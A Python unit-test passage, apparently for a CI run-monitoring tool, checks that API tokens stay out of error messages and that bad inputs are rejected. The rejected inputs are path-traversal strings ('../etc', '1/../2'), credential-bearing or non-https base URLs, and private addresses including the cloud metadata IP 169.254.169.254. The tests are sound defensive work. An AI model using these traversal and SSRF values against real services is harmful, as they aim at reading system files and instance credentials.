    def test_tokens_never_appear_in_errors_and_inputs_are_checked(self):
        with self.assertRaises(monitors.ProviderError) as e:
            monitors.monitor_runs(self.repo, "github", "smoke", {"token": "wrong-" + TOKEN}, _connect=self.connect)
        self.assertEqual(e.exception.status, 401)
        self.assertIn("Bad credentials", str(e.exception))
        self.assertNotIn(TOKEN, str(e.exception))
        self.hosts.clear()
        for body, msg in (({}, "token is required"), ({"token": "a b"}, "token is required"),
                          ({"token": "t", "baseUrl": "http://gitlab.corp"}, "https"), ({"token": "t", "baseUrl": "https://u:p@gitlab.corp"}, "https"),
                          ({"token": "t", "baseUrl": "https://gitlab.corp?x=1"}, "https"), ({"token": "t", "repo": "../etc"}, "owner/name"),
                          ({"token": "t", "repo": "a/b/c"}, "owner/name")):
            with self.assertRaisesRegex(ValueError, msg):
                monitors.monitor_runs(self.repo, "github", "smoke", body, _connect=self.connect)
        with self.assertRaisesRegex(ValueError, "not gitlab.com"):                 # origin is on github.com
            monitors.monitor_runs(self.repo, "gitlab", "smoke", {"token": "t"}, _connect=self.connect)
        with self.assertRaisesRegex(ValueError, "Invalid run id"):
            self.results("1/../2")
        self.assertEqual(self.hosts, [])
        # a self-hosted server the user configured is trusted (it may be on the company network); nothing else is
        monitors.monitor_runs(self.repo, "gitlab", "smoke", {"token": TOKEN, "baseUrl": "https://gitlab.corp/api/v4", "repo": "acme/api-tests"}, _connect=self.connect)
        self.assertEqual(self.hosts[-1], ("gitlab.corp", 443, True))
        for host in ("127.0.0.1", "localhost", "10.1.2.3", "169.254.169.254"):
            with self.assertRaisesRegex(monitors.ProviderError, "private address"):
                monitors._connect(host, 443, False)


if __name__ == "__main__":
    unittest.main()
